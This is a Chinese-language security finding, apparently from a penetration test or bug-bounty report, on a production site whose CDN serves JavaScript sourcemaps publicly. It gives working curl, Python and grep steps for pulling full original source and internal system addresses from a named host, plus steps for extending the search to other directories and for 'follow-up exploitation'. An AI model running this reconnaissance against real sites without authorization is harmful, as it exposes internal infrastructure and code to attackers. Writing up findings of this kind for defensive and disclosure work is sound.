# 生产 sourcemap 未剥离：前端 CDN 匿名下载 `.js.map` 还原全量源码与内部基础设施地址

## 一句话
webpack/Vite 构建默认会生成 `.js.map`。若发布时把 map 一起上传到公开 CDN/S3，任何人
都能从 `sourcesContent` 拿到格式化前的原始源码（含注释、内部域名、测试地址、API 路由），
比读压缩后的 bundle 高效得多。S3 根目录 403 AccessDenied 与单个对象可读并不矛盾。

## 前置条件
1. 目标前端由 CDN/S3/CloudFront 托管（响应头 `server: AmazonS3`、`x-amz-*`、`x-cache`）。
2. `.js.map` 与 `.js` 同目录且对象 ACL 为 public-read。
3. 能从 HTML 中取到当前 bundle 文件名（hash 会随发版变化）。

## 复现步骤

### 1) 取当前 bundle 名（不要写死 hash）
```bash
curl -sS --noproxy '*' "https://static.mocortech.com/mx-mini-program/mxc-web-otc-mini/index.0.8.124.en-US.html" -o index.html
grep -oE 'src="[^"]+\.js"' index.html
# src="index.679d4813abb79b8ad255.js"
```

### 2) 请求同名 sourcemap
```bash
curl -sS --noproxy '*' -D - \
  "https://static.mocortech.com/mx-mini-program/mxc-web-otc-mini/index.679d4813abb79b8ad255.js.map" \
  -o index.js.map
```

命中响应：
```http
HTTP/2 200
content-type: binary/octet-stream
content-length: 2803662
server: AmazonS3
cache-control: public,max-age=31536000
```

### 3) 解析 sourcemap
```python
import json
d = json.load(open('index.js.map'))
print(d['version'])                    # 3
print(len(d['sources']))               # 455
print(len(d['sourcesContent']))        # 455（完整原始源码）
src = '\n'.join(x for x in d['sourcesContent'] if x)
```

### 4) 从原始源码提取高价值线索
```bash
grep -aoE 'https?://[A-Za-z0-9._-]+' index.js.map | sort -u
grep -aoE '/api/[A-Za-z0-9/_{}.-]+' index.js.map | sort -u
```

本例命中的内部地址类型（均为注释或常量里带出来的）：
- `jira.<内部域>/browse/USER-871` —— 内部 Jira 工单
- `yapiadmin.<内部域>/project/525/interface/api/239010` —— YAPI 管理后台与接口 ID
- `oss-portal.<内部域>/risk-admin/riskControl/otcSell/auditList` —— 风控审核后台
- `web-infra.<内部域>` —— 基础设施平台
- `*.larksuite.com/wiki/...` —— 飞书内部 wiki
- `e.atomutest.com` —— 测试环境遥测

### 5) 横向扩展
同一站点通常不止一个入口。按页面/目录分别取：
- `mxc-web-otc-mini`：`index.*.js.map`、`common.*.js.map`、`vendors.*.js.map`
- `mxc-web-p2p-mini`：`p2p.home.*.js.map`、`common.*.js.map`
- 其它 `mx-mini-program/*` 子目录
每个都先从对应 HTML 里取真实文件名，再请求 `.map`。

## 判据
| 观察 | 结论 |
|---|---|
| `.js.map` 200 + JSON 且 `version=3` | sourcemap 可下载 |
| `sourcesContent` 数量与 `sources` 一致且非空 | 完整原始源码泄露 |
| 原始源码中出现 `jira` / `yapi` / `oss-portal` / 内部域 | 内部系统地址泄露 |
| `GET /` 或不存在对象 403 `AccessDenied` | 目录列举关闭，但对象级 public-read 成立 |
| `.js.map` 404/403 但 `.js` 200 | map 未发布或 ACL 不同；不要据此判定站点不可达 |

## 失败常见原因
- **404**：构建配置已关闭 sourcemap（`devtool: false` / Vite `build.sourcemap=false`）。
- **403**：对象存在但非 public-read，或 CDN 对 `.map` 单独做了规则。
- **返回 HTML**：SPA catch-all 回落；判据必须是 JSON 首字符 `{` 且能 `json.load`。
- **hash 写死**：发版后 404；必须每次从 HTML 现取。
- **只拿到空 `sourcesContent`**：部分构建只保留 `sources`/`mappings`，此时只能做文件名与路径推断。

## 后续利用
- 用 `sources` 还原目录结构，定位全部 `/api` 路由与参数名。
- 内部 Jira/YAPI/风控后台地址可用于后续资产测绘（注意授权边界）。
- 测试网/遥测域常与生产共用代码，可用来找环境差异与调试开关。